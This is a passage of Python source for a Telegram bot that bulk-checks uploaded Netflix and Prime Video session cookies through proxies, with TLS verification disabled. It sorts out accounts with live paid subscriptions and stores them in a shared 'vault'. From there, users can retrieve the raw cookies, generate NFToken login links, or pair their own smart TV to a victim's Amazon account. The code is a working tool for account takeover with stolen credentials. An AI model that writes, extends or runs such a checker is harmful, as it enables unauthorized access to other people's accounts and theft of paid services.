            "account_name": None, "is_subscribed": False, "plan": "Prime"}
    try:
        acc = requests.get(AMZ_ACCOUNT_URL, headers={**PV_HDRS, "Cookie": header},
                           allow_redirects=True, timeout=PV_TIMEOUT, verify=False)
        body = acc.text or ""
    except Exception as exc:
        return {"status": "error", "reason": str(exc)[:110], "info": info}
    low = body.lower()
    if '"isprime":true' in low or '"isprime": true' in low or "prime membership" in low:
        info["is_subscribed"] = True
    m = re.search(r'"name"\s*:\s*"([^"]{2,60})"', body)
    if m:
        info["account_name"] = m.group(1).strip()
    if not info["is_subscribed"]:
        return {"status": "free", "reason": "no prime subscription", "info": info}
    info["plan_key"] = "prime"
    return {"status": "hit", "info": info}


def pair_smart_tv(cookies, tv_code):
    code = re.sub(r"[^A-Za-z0-9]", "", tv_code or "").upper()
    if len(code) != 6:
        return {"success": False, "error": "TV code must be 6 characters"}
    header = pv_cookies_to_text(cookies)
    headers = {**PV_HDRS, "Cookie": header}
    try:
        resp = requests.get(AMZ_CBL_URL, headers=headers, allow_redirects=False,
                            timeout=PV_TIMEOUT, verify=False)
    except Exception as exc:
        return {"success": False, "error": f"CBL unreachable: {exc}"}
    if resp.status_code in (301, 302) and "signin" in (resp.headers.get("Location") or ""):
        return {"success": False, "error": "cookie logged out"}
    m = re.search(r'name="csrf"\s+value="([^"]+)"', resp.text or "")
    csrf = m.group(1) if m else ""
    try:
        resp2 = requests.post(AMZ_CBL_URL,
                              headers={**headers, "Content-Type": "application/x-www-form-urlencoded",
                                       "anti-csrftoken-a2z": csrf},
                              data={"code": code, "csrf": csrf, "appAction": "REGISTER_DEVICE"},
                              allow_redirects=True, timeout=PV_TIMEOUT, verify=False)
    except Exception as exc:
        return {"success": False, "error": f"pair failed: {exc}"}
    low = (resp2.text or "").lower()
    if resp2.status_code == 200 and ("success" in low or "registered" in low or "all set" in low):
        return {"success": True}
    return {"success": False, "error": f"no confirmation (http {resp2.status_code})"}


# ----------------------------------------------------------------------
# Netflix check via original pipeline
# ----------------------------------------------------------------------
def check_netflix_bundle(cookies, netscape_text):
    session = requests.Session()
    session.cookies.update(cookies)
    text, status, info = get_account_page(
        session, next_proxy(), request_timeout=15, fallback_account_page=True)
    if status != 200 or not text:
        if status in (301, 302):
            return {"status": "bad", "reason": "logged out", "info": {}}
        return {"status": "error", "reason": describe_http_error(status), "info": {}}
    info = info or extract_info(text)
    if not info.get("countryOfSignup") or info.get("countryOfSignup") == "null":
        return {"status": "bad", "reason": "incomplete account page", "info": info}
    if not is_subscribed_account(info):
        return {"status": "free", "reason": "no subscription", "info": info}
    if is_on_hold_account(info):
        return {"status": "free", "reason": "on hold", "info": info}
    plan_key, _folder, label = derive_output_plan_bucket(info, True)
    nftoken_data, _err = create_nftoken(cookies, 2)
    return {"status": "hit", "info": info, "plan_key": plan_key,
            "plan_label": label, "nftoken": nftoken_data}


# ----------------------------------------------------------------------
# Dedupe store
# ----------------------------------------------------------------------
def load_seen(svc):
    path = SEEN_FILES[svc]
    out = {}
    if not os.path.exists(path):
        return out
    cutoff = time.time() - SEEN_TTL_DAYS * 86400
    changed = False
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as fh:
            for line in fh:
                line = line.strip()
                if not line:
                    continue
                if "\t" in line:
                    ts_s, fp = line.split("\t", 1)
                    try:
                        ts = float(ts_s)
                    except ValueError:
                        continue
                else:
                    ts, fp, changed = time.time(), line, True
                if ts >= cutoff:
                    out[fp] = ts
                else:
                    changed = True
    except Exception:
        pass
    if changed:
        rewrite_seen(svc, out)
    return out


def rewrite_seen(svc, mapping):
    tmp = SEEN_FILES[svc] + ".tmp"
    with open(tmp, "w", encoding="utf-8") as fh:
        for fp, ts in mapping.items():
            fh.write("%.0f\t%s\n" % (ts, fp))
    os.replace(tmp, SEEN_FILES[svc])


def add_seen(svc, fps):
    if not fps:
        return
    mapping = load_seen(svc)
    now = time.time()
    for fp in fps:
        mapping[fp] = now
    rewrite_seen(svc, mapping)


def reset_seen(svc=None):
    removed = 0
    for s in ([svc] if svc else list(SEEN_FILES)):
        if os.path.exists(SEEN_FILES[s]):
            try:
                os.remove(SEEN_FILES[s])
                removed += 1
            except Exception:
                pass
    return removed


# ----------------------------------------------------------------------
# Vault
# ----------------------------------------------------------------------
def vault_path(chat_id, svc):
    return os.path.join(ACC_DIR, f"{chat_id}_{svc}.json")


def load_vault(chat_id, svc):
    path = vault_path(chat_id, svc)
    if not os.path.exists(path):
        return []
    try:
        with open(path, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        return data if isinstance(data, list) else []
    except Exception:
        return []


def save_vault(chat_id, svc, items):
    tmp = vault_path(chat_id, svc) + ".tmp"
    with open(tmp, "w", encoding="utf-8") as fh:
        json.dump(items, fh, indent=2, ensure_ascii=False)
    os.replace(tmp, vault_path(chat_id, svc))


def vault_fps(chat_id, svc):
    return {i.get("fp") for i in load_vault(chat_id, svc) if i.get("fp")}


def store_account(chat_id, svc, record):
    items = load_vault(chat_id, svc)
    items.append(record)
    save_vault(chat_id, svc, items)


def update_account(chat_id, svc, idx, patch):
    items = load_vault(chat_id, svc)
    if 0 <= idx < len(items):
        items[idx].update(patch)
        save_vault(chat_id, svc, items)
        return items[idx]
    return None


def token_valid(item):
    return bool(item.get("nftoken")) and int(item.get("nftoken_exp") or 0) > time.time() + 120


def ensure_nftoken(chat_id, svc, idx):
    items = load_vault(chat_id, svc)
    if idx >= len(items):
        return None, "account not found"
    item = items[idx]
    if token_valid(item):
        return item["nftoken"], None
    data, err = create_nftoken(cookies_dict_from_netscape(item.get("payload", "")), 3)
    if not data:
        return None, err or "token generation failed"
    exp = get_nftoken_expiry_unix(data["expires_at_utc"]) or int(
        time.time() + NFTOKEN_TTL_HOURS * 3600)
    update_account(chat_id, svc, idx, {"nftoken": data["token"], "nftoken_exp": exp})
    return data["token"], None


# ----------------------------------------------------------------------
# Telegram API
# ----------------------------------------------------------------------
def api(method, files=None, **params):
    url = f"{TELEGRAM_API}/{method}"
    for _ in range(3):
        try:
            if files:
                resp = requests.post(url, data=params, files=files, timeout=120)
            else:
                resp = requests.post(url, json=params, timeout=60)
            data = resp.json()
            if data.get("ok"):
                return data.get("result")
            if data.get("error_code") == 429:
                time.sleep(int((data.get("parameters") or {}).get("retry_after", 2)))
                continue
            return None
        except Exception:
            time.sleep(1.5)
    return None


def send_message(chat_id, text, keyboard=None, preview=False):
    params = {"chat_id": chat_id, "text": text, "parse_mode": "HTML",
              "disable_web_page_preview": not preview}
    if keyboard:
        params["reply_markup"] = {"inline_keyboard": keyboard}
    return api("sendMessage", **params)


def edit_message(chat_id, message_id, text, keyboard=None):
    params = {"chat_id": chat_id, "message_id": message_id, "text": text,
              "parse_mode": "HTML", "disable_web_page_preview": True}
    if keyboard:
        params["reply_markup"] = {"inline_keyboard": keyboard}
    return api("editMessageText", **params)


def answer_cb(cb_id, text=""):
    return api("answerCallbackQuery", callback_query_id=cb_id, text=text[:190])


def send_document(chat_id, path, caption=""):
    try:
        with open(path, "rb") as fh:
            return api("sendDocument",
                       files={"document": (os.path.basename(path), fh, "application/zip")},
                       chat_id=chat_id, caption=caption[:900], parse_mode="HTML")
    except Exception as exc:
        log(f"send_document failed: {exc}")
        return None


def download_file(file_id, dest):
    """Retried download with a fresh getFile each attempt."""
    last = None
    for attempt in range(3):
        try:
            res = api("getFile", file_id=file_id) or {}
            fpath = res.get("file_path")
            if not fpath:
                raise RuntimeError("getFile returned no path")
            url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fpath}"
            with requests.get(url, stream=True, timeout=(10, 120),
                              headers={"Connection": "close"}) as resp:
                resp.raise_for_status()
                with open(dest, "wb") as fh:
                    for chunk in resp.iter_content(65536):
                        if chunk:
                            fh.write(chunk)
            if os.path.getsize(dest) > 0:
                return dest
            raise RuntimeError("empty file")
        except Exception as exc:
            last = exc
            try:
                if os.path.exists(dest):
                    os.remove(dest)
            except Exception:
                pass
            time.sleep(1.5 * (attempt + 1))
    raise last or RuntimeError("download failed")


# ----------------------------------------------------------------------
# Animation
# ----------------------------------------------------------------------
SPIN = ["◐", "◓", "◑", "◒"]
PULSE = ["▁", "▂", "▃", "▄", "▅", "▆", "▇", "█", "▇", "▆", "▅", "▄", "▃", "▂"]


class LiveStatus:
    def __init__(self, chat_id, svc, total):
        self.chat_id, self.svc, self.total = chat_id, svc, total
        self.done = self.hits = self.free = self.bad = self.errors = 0
        self.started = time.time()
        self.message_id = None
        self.lock = threading.Lock()
        self.stop = threading.Event()
        self.thread = None

    def start(self):
        self.thread = threading.Thread(target=self._loop, daemon=True)
        self.thread.start()

    def bump(self, key):
        with self.lock:
            setattr(self, key, getattr(self, key) + 1)
            self.done += 1

    def render(self, finished=False):
        with self.lock:
            elapsed = max(time.time() - self.started, 0.001)
            cpm = int(self.done / elapsed * 60)
            pct = 100 if self.total == 0 else int(self.done / self.total * 100)
            filled = int(14 * pct / 100)
            bar = "█" * filled + "░" * (14 - filled)
            spin = "✔" if finished else SPIN[int(elapsed * 4) % len(SPIN)]
            pulse = "█" if finished else PULSE[int(elapsed * 6) % len(PULSE)]
            head = "🏁 <b>Finished</b>" if finished else f"{spin} <b>Checking…</b>"
            text = (f"{head}\n{SERVICE_ICON[self.svc]} <b>{SERVICE_LABEL[self.svc]}</b>\n"
                    f"<code>{bar}</code> {pct}%\n\n"
                    f"✅ Hits <b>{self.hits}</b>   ⬜ Free <b>{self.free}</b>\n"
                    f"⛔ Dead <b>{self.bad}</b>   ⚠️ Errors <b>{self.errors}</b>\n\n"
                    f"⚡ {pulse} {cpm} CPM\n📦 {self.done} / {self.total}")
            label = (f"✔ Done {self.done}/{self.total}" if finished
                     else f"{spin} Working {self.done}/{self.total} {pulse}")
            return text, [[{"text": label, "callback_data": "nop"},
                           {"text": f"📊 {cpm} CPM", "callback_data": "nop"}]]

    def _loop(self):
        text, kb = self.render()
        res = send_message(self.chat_id, text, kb)
        if res:
            self.message_id = res.get("message_id")
        while not self.stop.wait(ANIM_INTERVAL):
            if self.message_id:
                text, kb = self.render()
                edit_message(self.chat_id, self.message_id, text, kb)

    def finish(self):
        self.stop.set()
        if self.thread:
            self.thread.join(timeout=3)
        if self.message_id:
            text, kb = self.render(finished=True)
            edit_message(self.chat_id, self.message_id, text, kb)


# ----------------------------------------------------------------------
# Unpacking
# ----------------------------------------------------------------------
def run_tool(cmd, cwd):
    try:
        return subprocess.run(cmd, cwd=cwd, capture_output=True, timeout=300).returncode == 0
    except Exception:
        return False


def extract_rar(path, dest):
    os.makedirs(dest, exist_ok=True)
    base = os.path.dirname(path)
    for cmd in (["bsdtar", "-xf", path, "-C", dest],
                ["7z", "x", "-y", "-o" + dest, path],
                ["unrar", "x", "-o+", "-y", path, dest + "/"]):
        if run_tool(cmd, base):
            return True
    try:
        import rarfile
        with rarfile.RarFile(path) as rf:
            rf.extractall(dest)
        return True
    except Exception:
        return False


def unpack_archive(src, dest):
    os.makedirs(dest, exist_ok=True)
    ext = os.path.splitext(src)[1].lower()
    if ext == ".zip":
        try:
            with zipfile.ZipFile(src) as zf:
                if zf.testzip():
                    raise zipfile.BadZipFile("corrupt")
                zf.extractall(dest)
        except Exception:
            if not extract_rar(src, dest):
                raise ValueError("invalid zip")
    elif ext == ".rar":
        if not extract_rar(src, dest):
            raise ValueError("invalid rar")
    else:
        return [src]
    found = []
    for root, _dirs, names in os.walk(dest):
        for name in names:
            if name.lower().endswith((".txt", ".json")):
                found.append(os.path.join(root, name))
    return found


# ----------------------------------------------------------------------
# Job runner
# ----------------------------------------------------------------------
def fingerprint(svc, cookies):
    key = (cookies.get("NetflixId") if svc == "nf"
           else (cookies.get("at-main") or cookies.get("session-token")))
    return hashlib_sha1(key or json.dumps(cookies, sort_keys=True))


def hashlib_sha1(text):
    import hashlib
    return hashlib.sha1(str(text).encode("utf-8", "ignore")).hexdigest()


def run_job(chat_id, svc, tasks, job_dir):
    try:
        if not tasks:
            send_message(chat_id, "⚠️ Job started with 0 cookies.")
            return
        out_dir = os.path.join(job_dir, "out")
        os.makedirs(out_dir, exist_ok=True)
        status = LiveStatus(chat_id, svc, len(tasks))
        status.start()

        lock = threading.Lock()
        queue_ = list(tasks)
        queue_.reverse()
        reasons = []

        def worker():
            while True:
                with lock:
                    if not queue_:
                        return
                    task = queue_.pop()
                try:
                    if svc == "nf":
                        result = check_netflix_bundle(task["cookies"], task["netscape"])
                    else:
                        result = check_prime_cookie(task["cookies"])
                except Exception as exc:
                    result = {"status": "error", "reason": str(exc)[:110], "info": {}}

                state = result.get("status")
                info = result.get("info") or {}
                if state == "hit":
                    fp = fingerprint(svc, task["cookies"])
                    if svc == "nf":
                        plan_key = result.get("plan_key") or "unknown"
                        label = result.get("plan_label") or PLAN_LABEL.get(plan_key, plan_key)
                        nft = result.get("nftoken") or {}
                        payload = format_cookie_file(info, task["netscape"], RUNTIME_CONFIG,
                                                     True, nft)
                        ext = ".txt"
                    else:
                        plan_key, label = "prime", "Prime"
                        nft = {}
                        payload = (f"Plan: Prime\nCountry: {info.get('country', 'XX')}\n"
                                   f"Account: {info.get('account_name') or '-'}\n\n"
                                   f"{task['raw'].strip()}\n")
                        ext = ".txt"
                    record = {
                        "fp": fp, "plan": plan_key, "plan_label": label,
                        "email": info.get("email") or info.get("account_name") or "",
                        "country": (info.get("countryOfSignup") or info.get("country") or "XX").upper(),
                        "payload": task["netscape"] if svc == "nf" else task["raw"],
                        "nftoken": nft.get("token") or "",
                        "nftoken_exp": get_nftoken_expiry_unix(nft.get("expires_at_utc")) or 0,
                        "added": datetime.now().strftime("%Y-%m-%d %H:%M"),
                    }
                    with lock:
                        store_account(chat_id, svc, record)
                        fname = (f"{plan_key}_{record['country']}_"
                                 f"{record['fp'][:8]}{ext}")
                        write_text_file_safely(os.path.join(out_dir, fname), payload)
                    status.bump("hits")
                elif state == "free":
                    status.bump("free")
                elif state == "error":
                    status.bump("errors")
                    if len(reasons) < 5:
                        reasons.append(result.get("reason", "error"))
                else:
                    status.bump("bad")
                    if len(reasons) < 5:
                        reasons.append(result.get("reason", "dead"))

        pool = max(1, min(THREADS, MAX_THREADS, len(tasks)))
        threads = [threading.Thread(target=worker, daemon=True) for _ in range(pool)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        status.finish()

        if status.hits == 0:
            text = ("😕 <b>No membership accounts found.</b>\n"
                    f"Checked {status.done} — dead {status.bad}, free {status.free}, "
                    f"errors {status.errors}.")
            if reasons:
                text += "\n\n<b>Sample reasons</b>\n" + "\n".join("• " + esc(r) for r in reasons)
            send_message(chat_id, text)
            return

        zip_path = os.path.join(job_dir, f"{svc}_hits_{os.path.basename(job_dir)}.zip")
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
            for name in sorted(os.listdir(out_dir)):
                zf.write(os.path.join(out_dir, name), name)
        send_document(chat_id, zip_path,
                      f"📦 <b>{SERVICE_LABEL[svc]}</b>\n✅ {status.hits} hit(s)\n"
                      f"⬜ {status.free} free\n⛔ {status.bad} dead\n⚠️ {status.errors} error")
        send_message(chat_id, "✨ Open the vault to log in:",
                     [[{"text": "📂 Browse accounts", "callback_data": f"v|{svc}|all|0"}]])
    except Exception:
        log("run_job crashed:\n" + traceback.format_exc())
        send_message(chat_id, "❌ Job crashed:\n<code>"
                     + esc(traceback.format_exc()[-400:]) + "</code>")


def build_tasks(content, svc):
    tasks = []
    if svc == "nf":
        for bundle in extract_netflix_cookie_bundles(content):
            if not has_required_netflix_cookies(bundle["cookies"]):
                continue
            tasks.append({"cookies": bundle["cookies"],
                          "netscape": bundle["netscape_text"],
                          "raw": bundle["netscape_text"]})
    else:
        blocks = re.split(r"\n\s*\n|\n\s*={3,}\s*\n", content.replace("\r\n", "\n"))
        for block in blocks:
            block = block.strip()
            if not block:
                continue
            cookies = pv_cookies_from_text(block)
            if cookies:
                tasks.append({"cookies": cookies, "netscape": block, "raw": block})
    return tasks


def handle_document(chat_id, doc):
    name = doc.get("file_name") or "upload.txt"
    ext = os.path.splitext(name)[1].lower()
    if ext not in ALLOWED_EXTS:
        send_message(chat_id, "❌ Only <b>.txt</b>, <b>.zip</b> or <b>.rar</b> are accepted.")
        return
    if (doc.get("file_size") or 0) > MAX_UPLOAD_BYTES:
        send_message(chat_id, f"❌ Too large. Limit is {MAX_UPLOAD_MB} MB.")
        return
    svc = PENDING.get(chat_id, {}).get("svc")
    if not svc:
        send_message(chat_id, "Pick a service first:", [[
            {"text": "🔴 Netflix", "callback_data": "s|nf"},
            {"text": "🔵 Prime Video", "callback_data": "s|pv"}]])
        return

    job_dir = os.path.join(JOBS_DIR, new_job_id())
    in_dir = os.path.join(job_dir, "in")
    os.makedirs(in_dir, exist_ok=True)
    local = os.path.join(in_dir, name)
    try:
        download_file(doc.get("file_id"), local)
    except Exception as exc:
        send_message(chat_id, f"❌ Download failed after 3 tries: {esc(exc)}")
        return

    try:
        files = unpack_archive(local, os.path.join(in_dir, "x"))
    except ValueError as exc:
        send_message(chat_id, f"❌ {esc(str(exc))}")
        return

    tasks, batch_seen = [], set()
    for file_path in files:
        try:
            with open(file_path, "r", encoding="utf-8", errors="ignore") as fh:
                content = fh.read()
        except Exception:
            continue
        for task in build_tasks(content, svc):
            fp = fingerprint(svc, task["cookies"])
            if fp in batch_seen:
                continue
            batch_seen.add(fp)
            tasks.append(task)

    if not tasks:
        send_message(chat_id, "❌ No usable cookies recognised.\n"
                              "Send Netscape export, JSON export or one "
                              "<code>name=value; …</code> cookie per line.")
        return

    vault = vault_fps(chat_id, svc)
    seen = load_seen(svc)
    fresh, dupes = [], 0
    for task in tasks:
        fp = fingerprint(svc, task["cookies"])
        if fp in vault or fp in seen:
            dupes += 1
            continue
        vault.add(fp)
        fresh.append(task)

    if not fresh:
        send_message(chat_id, f"ℹ️ All <b>{dupes}</b> cookies are already known.\n\n"
                              "Use /resetseen.")
        return

    add_seen(svc, [fingerprint(svc, t["cookies"]) for t in fresh])
    send_message(chat_id, f"{SERVICE_ICON[svc]} <b>{SERVICE_LABEL[svc]}</b>\n"
                          f"📥 {len(fresh)} queued\n♻️ {dupes} skipped\n"
                          f"⚡ {min(THREADS, len(fresh))} threads")
    threading.Thread(target=run_job, args=(chat_id, svc, fresh, job_dir),
                     daemon=True).start()


# ----------------------------------------------------------------------
# UI
# ----------------------------------------------------------------------
PENDING = {}


def is_admin(chat_id):
    return (not ADMIN_CHAT_IDS) or str(chat_id) in ADMIN_CHAT_IDS


def main_menu(chat_id):
    rows = [[{"text": "🔴 Netflix", "callback_data": "s|nf"},
             {"text": "🔵 Prime Video", "callback_data": "s|pv"}],
            [{"text": "📂 Netflix accounts", "callback_data": "v|nf|all|0"},
             {"text": "📂 Prime accounts", "callback_data": "v|pv|all|0"}]]
    if is_admin(chat_id):
        rows.append([{"text": "♻️ Reset seen DB", "callback_data": "r|all"},
                     {"text": "📊 Stats", "callback_data": "z|"}])
    return rows


def vault_rows(chat_id, svc, plan, page):
    items = load_vault(chat_id, svc)
    plans = [p for p in PLAN_ORDER + ["extra_member_premium", "prime"]
             if any(i.get("plan") == p for i in items)]
    rows = []
    if plans:
        row = []
        for p in plans:
            row.append({"text": ("• " if plan == p else "") + PLAN_LABEL.get(p, p),
                        "callback_data": f"v|{svc}|{p}|0"})
        rows.append(row)
    rows.append([{"text": "• All" if plan == "all" else "All",
                  "callback_data": f"v|{svc}|all|0"}])
    filtered = [i for i in items if plan == "all" or i.get("plan") == plan]
    start = page * 10
    for offset, item in enumerate(filtered[start:start + 10]):
        rows.append([{"text": f"{item.get('plan_label', '?')} | {item.get('country', 'XX')}",
                      "callback_data": f"a|{svc}|{start + offset}"}])
    nav = []
    if page > 0:
        nav.append({"text": "◀️ Prev", "callback_data": f"v|{svc}|{plan}|{page - 1}"})
    if start + 10 < len(filtered):
        nav.append({"text": "Next ▶️", "callback_data": f"v|{svc}|{plan}|{page + 1}"})
    if nav:
        rows.append(nav)
    rows.append([{"text": "🏠 Menu", "callback_data": "m|"}])
    return rows, len(filtered)


def render_vault(chat_id, svc, plan, page):
    rows, total = vault_rows(chat_id, svc, plan, page)
    if total == 0:
        text = f"{SERVICE_ICON[svc]} <b>{SERVICE_LABEL[svc]} vault</b>\n\nEmpty. Ask an admin to run a check."
    else:
        text = f"{SERVICE_ICON[svc]} <b>{SERVICE_LABEL[svc]} vault</b>\n{total} account(s)\n\nTap one to view."
    return text, rows


def account_card(chat_id, svc, idx):
    items = load_vault(chat_id, svc)
    if idx < 0 or idx >= len(items):
        return "❌ Account not found.", [[{"text": "🏠 Menu", "callback_data": "m|"}]]
    item = items[idx]
    state = "✅ fresh" if token_valid(item) else ("♻️ expired" if item.get("nftoken") else "—")
    text = (f"{SERVICE_ICON[svc]} <b>{SERVICE_LABEL[svc]} account</b>\n\n"
            f"📦 Plan: <b>{esc(item.get('plan_label', '-'))}</b>\n"
            f"🌍 Country: <b>{esc(item.get('country', 'XX'))}</b>\n"
            f"📧 Login: <code>{esc(mask(item.get('email')))}</code>\n"
            f"🔑 NFToken: {state}\n"
            f"🗓 Added: {esc(item.get('added', '-'))}\n"
            f"🆔 <code>{esc((item.get('fp') or '')[:12])}</code>")
    rows = [[{"text": "🔐 Get cookie + links", "callback_data": f"k|{svc}|{idx}"}]]
    if svc == "nf":
        rows.append([{"text": "♻️ Refresh NFToken", "callback_data": f"g|{svc}|{idx}"}])
    else:
        rows.append([{"text": "📺 Activate TV", "callback_data": f"t|{svc}|{idx}"}])
    rows.append([{"text": "⬅️ Back", "callback_data": f"v|{svc}|all|0"},
                 {"text": "🏠 Menu", "callback_data": "m|"}])
    return text, rows


def cmd_start(chat_id, user):
    name = esc(user.get("first_name") or user.get("username") or "there")
    role = "admin — checks enabled" if is_admin(chat_id) else "guest — browsing only"
    text = f"👋 Welcome <b>{name}</b>\n\n🔖 Role: {role}\n\n🗝 Both vaults are open to you."
    if is_admin(chat_id):
        text += "\n\n📤 Pick a service, then send <b>.txt</b>, <b>.zip</b> or <b>.rar</b>."
    send_message(chat_id, text, main_menu(chat_id))


def cmd_stats(chat_id):
    send_message(chat_id, f"📊 Netflix <b>{len(load_vault(chat_id, 'nf'))}</b>\n"
                          f"📊 Prime <b>{len(load_vault(chat_id, 'pv'))}</b>\n"
                          f"⚡ Threads <b>{THREADS}</b>\n♻️ TTL <b>{SEEN_TTL_DAYS}d</b>\n"
                          f"🌐 Proxies <b>{len(PROXIES)}</b>", main_menu(chat_id))


# ----------------------------------------------------------------------
# Router
# ----------------------------------------------------------------------
def on_callback(cb):
    chat_id = cb["message"]["chat"]["id"]
    mid = cb["message"]["message_id"]
    parts = (cb.get("data") or "").split("|")
    kind = parts[0]
    answer_cb(cb["id"])

    if kind == "nop":
        return
    if kind == "m":
        edit_message(chat_id, mid, "🏠 <b>Menu</b>", main_menu(chat_id))
    elif kind == "z":
        edit_message(chat_id, mid, f"📊 Netflix <b>{len(load_vault(chat_id, 'nf'))}</b>\n"
                                   f"📊 Prime <b>{len(load_vault(chat_id, 'pv'))}</b>\n"
                                   f"⚡ Threads <b>{THREADS}</b>", main_menu(chat_id))
    elif kind == "r":
        if not is_admin(chat_id):
            return
        reset_seen(None)
        edit_message(chat_id, mid, "♻️ Duplicate history cleared.", main_menu(chat_id))
    elif kind == "s":
        svc = parts[1]
        PENDING.setdefault(chat_id, {})["svc"] = svc
        rows = [[{"text": "📂 Open vault", "callback_data": f"v|{svc}|all|0"},
                 {"text": "🏠 Menu", "callback_data": "m|"}]]
        if is_admin(chat_id):
            text = f"{SERVICE_ICON[svc]} <b>{SERVICE_LABEL[svc]}</b> selected.\n\n📤 Send .txt / .zip / .rar."
        else:
            text = f"{SERVICE_ICON[svc]} <b>{SERVICE_LABEL[svc]}</b> selected.\n\n🔒 Checking is admin-only."
        edit_message(chat_id, mid, text, rows)
    elif kind == "v":
        svc, plan = parts[1], parts[2] if len(parts) > 2 else "all"
        page = int(parts[3]) if len(parts) > 3 and parts[3].isdigit() else 0
        text, rows = render_vault(chat_id, svc, plan, page)
        edit_message(chat_id, mid, text, rows)
    elif kind == "a":
        svc = parts[1]
        idx = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        text, rows = account_card(chat_id, svc, idx)
        edit_message(chat_id, mid, text, rows)
    elif kind == "g":
        svc = parts[1]
        idx = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        edit_message(chat_id, mid, "♻️ Regenerating NFToken…")
        token, err = ensure_nftoken(chat_id, svc, idx)
        text, rows = account_card(chat_id, svc, idx)
        edit_message(chat_id, mid, ("❌ " + esc(err) + "\n\n" if err else "✨ Token refreshed.\n\n") + text, rows)
    elif kind == "k":
        svc = parts[1]
        idx = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        items = load_vault(chat_id, svc)
        if idx >= len(items):
            return
        item = items[idx]
        token = item.get("nftoken") or ""
        if svc == "nf" and not token_valid(item):
            send_message(chat_id, "♻️ Token expired — generating a new one…")
            token, err = ensure_nftoken(chat_id, svc, idx)
            if err:
                send_message(chat_id, f"⚠️ {esc(err)}")
                token = item.get("nftoken") or ""
        if svc == "nf":
            payload = item.get("payload", "")
            send_message(chat_id, f"<pre>{esc(payload)}</pre>")
            links = build_nftoken_links(token, "both") if token else []
            lines = "\n".join(f"▸ {lbl}: {url}" for lbl, url in links) or "▸ https://www.netflix.com/login"
            send_message(chat_id, "🔗 <b>Login links</b>\n" + lines,
                         [[{"text": "⬅️ Back", "callback_data": f"a|{svc}|{idx}"}]], preview=True)
        else:
            send_message(chat_id, f"<pre>{esc(item.get('payload', ''))}</pre>")
            send_message(chat_id, "🔗 https://www.amazon.com/gp/video/settings",
                         [[{"text": "⬅️ Back", "callback_data": f"a|{svc}|{idx}"}]], preview=True)
    elif kind == "t":
        svc = parts[1]
        idx = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        PENDING.setdefault(chat_id, {})["tv"] = (svc, idx)
        send_message(chat_id, "📺 Send the <b>6-character</b> TV code.")


def on_message(msg):
    chat_id = msg["chat"]["id"]
    user = msg.get("from") or {}
    text = (msg.get("text") or "").strip()

    if "document" in msg:
        if not is_admin(chat_id):
            send_message(chat_id, "⛔ Checking is admin-only. Browsing is open:",
                         [[{"text": "📂 Netflix", "callback_data": "v|nf|all|0"},
                           {"text": "📂 Prime", "callback_data": "v|pv|all|0"}]])
            return
        handle_document(chat_id, msg["document"])
        return

    if text.startswith("/"):
        cmd = text.split()[0].lower().lstrip("/").split("@")[0]
        if cmd in ("start", "menu"):
            cmd_start(chat_id, user)
        elif cmd == "help":
            send_message(chat_id, "▸ /start ▸ /netflix ▸ /prime ▸ /accounts\n"
                                  "▸ /resetseen ▸ /resetsvc nf|pv ▸ /stats ▸ /ping",
                         main_menu(chat_id))
        elif cmd == "netflix":
            PENDING.setdefault(chat_id, {})["svc"] = "nf"
            send_message(chat_id, "🔴 Netflix selected. 📤 Send .txt / .zip / .rar.")
        elif cmd == "prime":
            PENDING.setdefault(chat_id, {})["svc"] = "pv"
            send_message(chat_id, "🔵 Prime selected. 📤 Send .txt / .zip / .rar.")
        elif cmd == "accounts":
            send_message(chat_id, "📂 Choose a vault:", [[
                {"text": "🔴 Netflix", "callback_data": "v|nf|all|0"},
                {"text": "🔵 Prime", "callback_data": "v|pv|all|0"}]])
        elif cmd == "resetseen":
            send_message(chat_id, f"♻️ Cleared ({reset_seen(None)} file(s)).", main_menu(chat_id))
        elif cmd == "resetsvc":
            arg = text.split()[1].lower() if len(text.split()) > 1 else ""
            if arg in ("nf", "netflix"):
                send_message(chat_id, f"♻️ Netflix cleared ({reset_seen('nf')}).")
            elif arg in ("pv", "prime"):
                send_message(chat_id, f"♻️ Prime cleared ({reset_seen('pv')}).")
            else:
                send_message(chat_id, "Usage: /resetsvc nf  or  /resetsvc pv")
        elif cmd == "stats":
            cmd_stats(chat_id)
        elif cmd == "ping":
            send_message(chat_id, "🏓 pong")
        else:
            send_message(chat_id, "❓ Unknown command. /help")
        return

    pending = PENDING.get(chat_id) or {}
    if pending.get("tv") and text:
        svc, idx = pending.pop("tv")
        items = load_vault(chat_id, svc)
        if idx >= len(items):
            send_message(chat_id, "❌ Account vanished.")
            return
        send_message(chat_id, f"📺 Pairing <code>{esc(text)}</code>…")
        result = pair_smart_tv(pv_cookies_from_text(items[idx].get("payload", "")), text)
        send_message(chat_id, "✅ TV activated." if result.get("success")
                     else f"❌ {esc(result.get('error', 'failed'))}")


def set_commands():
    api("setMyCommands", commands=[
        {"command": "start", "description": "Main menu"},
        {"command": "netflix", "description": "Check Netflix"},
        {"command": "prime", "description": "Check Prime Video"},
        {"command": "accounts", "description": "Browse vault"},
        {"command": "resetseen", "description": "Clear duplicate history"},
        {"command": "stats", "description": "Stored counts"},
        {"command": "help", "description": "Help"},
    ])


def main():
    log(f"threads={THREADS} proxies={len(PROXIES)}")
    log(f"bot up: @{(api('getMe') or {}).get('username')}")
    set_commands()
    offset = 0
    while True:
        try:
            updates = api("getUpdates", offset=offset, timeout=40,
                          allowed_updates=["message", "callback_query"])
            for upd in updates or []:
                offset = upd["update_id"] + 1
                try:
                    if "callback_query" in upd:
                        on_callback(upd["callback_query"])
                    elif "message" in upd:
                        on_message(upd["message"])
                except Exception:
                    log("handler error:\n" + traceback.format_exc())
        except KeyboardInterrupt:
            break
        except Exception:
            log("poll error:\n" + traceback.format_exc())
            time.sleep(2)


if __name__ == "__main__":
    main()
